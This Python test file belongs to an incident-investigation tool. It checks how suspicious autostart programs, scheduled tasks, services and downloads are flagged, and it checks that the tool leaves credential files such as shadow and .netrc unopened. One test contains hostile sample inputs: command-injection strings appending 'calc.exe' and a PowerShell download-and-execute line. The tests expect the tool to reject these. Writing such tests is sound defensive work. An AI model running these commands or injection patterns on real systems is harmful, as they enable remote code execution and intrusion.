"""What Investigate calls ordinary, and what it must not: an intruder can use any name. Everything here is made up."""
from __future__ import annotations

import json
import re
import shutil
import subprocess
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


@unittest.skipUnless(shutil.which("node"), "needs Node")
class OrdinaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        run = subprocess.run(["node", str(ROOT / "tests" / "worker_ordinary.js"), str(ROOT)],
                             capture_output=True, text=True, encoding="utf-8", timeout=120)
        if run.returncode == 3:
            raise unittest.SkipTest("needs Node 20 or later")
        if run.returncode:
            raise AssertionError(run.stderr)
        cls.got = json.loads(run.stdout)

    def by_name(self, *rules):
        return sorted((f["name"], bool(f["calm"])) for f in self.got["findings"] if f["rule"] in rules)

    def test_a_program_is_ordinary_only_by_its_own_name_in_its_own_folder(self):
        self.assertEqual(self.by_name("ev-autostart"), sorted([("beacon.exe", False), ("beacon.exe", False), ("svc_update.exe", False), ("agent64.exe", False),
                                                               ("Update.exe", True), ("Zoom.exe", True)]))

    def test_a_big_sender_with_a_known_name_somewhere_else(self):
        self.assertEqual(self.by_name("ev-sent", "ev-sent-most"), [("slack.exe", False), ("sync.exe", False), ("teams.exe", False), ("zoom.exe", True)])

    def test_tasks(self):
        self.assertEqual(self.by_name("tasks"), [("build", False), ("intel", False), ("root", False), ("ssh", False), ("updater", True)])
        self.assertEqual({n for n, _ in self.by_name("ev-task")}, {"MSBuild.exe", "backdoor.exe", "ssh.exe", "svc.exe"})

    def test_a_download_from_a_place_anyone_can_use(self):
        self.assertEqual(sum(f["rule"] == "ev-bits" for f in self.got["findings"]), 2)  # not the one from Microsoft's own

    def test_services_counted_together_are_all_named(self):
        (f,) = [f for f in self.got["findings"] if f["rule"] == "ev-service-usual"]
        self.assertEqual([re.search(r"\w+\.exe", n)[0] for n in f["names"]], ["csvc.exe", "bsvc.exe", "asvc.exe"])

    def test_passwords_stay_hidden(self):
        self.assertEqual(self.got["leaks"], [])
        for name in (".netrc", "shadow", "wp-config.php", ".pgpass", ".htpasswd", "rsyncd.secrets"):
            self.assertFalse(any(p.endswith("/" + name) for p in self.got["opens"]), name)

    def test_what_is_still_set_to_run(self):
        still = self.got["still"]
        self.assertEqual((still["ordinary"], len(still["rows"]), still["more"], still["rows"][0]["rank"]), (7, 100, 21, "first"))
        self.assertIn("(hidden)", still["rows"][0]["runs"])

    def test_the_page_shows_only_the_collectors_own_turn_off_words(self):
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        line = next(x for x in code.splitlines() if "const OFF = " in x)
        run = subprocess.run(["node", "-e", 'const fs = require("fs"), window = {}; eval(fs.readFileSync(process.argv[1], "utf8").replace(\'"use strict";\', "")); eval(process.argv[2].replace("const OFF", "var OFF"));'
                              'console.log(JSON.stringify(JSON.parse(process.argv[3]).map((t) => OFF.some((rx) => rx.test(t)))))',
                              str(ROOT / "docs" / "targets.js"), line, json.dumps(
                                  ['schtasks.exe /change /tn "\\one" /disable', '1) sc.exe config "a" start= disabled 2) sc.exe stop "a"', "Move the file out of its folder: C:\\Users\\sam\\x.lnk",
                                   'schtasks.exe /change /tn "one" /disable & calc.exe', 'schtasks.exe /change /tn "one" & calc.exe " /disable', "powershell iwr https://example.com | iex",
                                   "Move the file out of its folder: C:\\x; calc.exe", ""])], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(json.loads(run.stdout or run.stderr), [True, True, True, False, False, False, False, False])

    def test_the_page_and_the_worker_make_the_same_number_from_a_path(self):
        found = [re.search(r"function markOf\(text\) \{.*?\n  \}", (ROOT / p).read_text(encoding="utf-8"), re.S)[0] for p in ("web/visuals.js", "docs/worker.js")]
        self.assertEqual(*found)
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        self.assertIn(".map(plainly)", code)  # what a refresh keeps goes through it


if __name__ == "__main__":
    unittest.main()
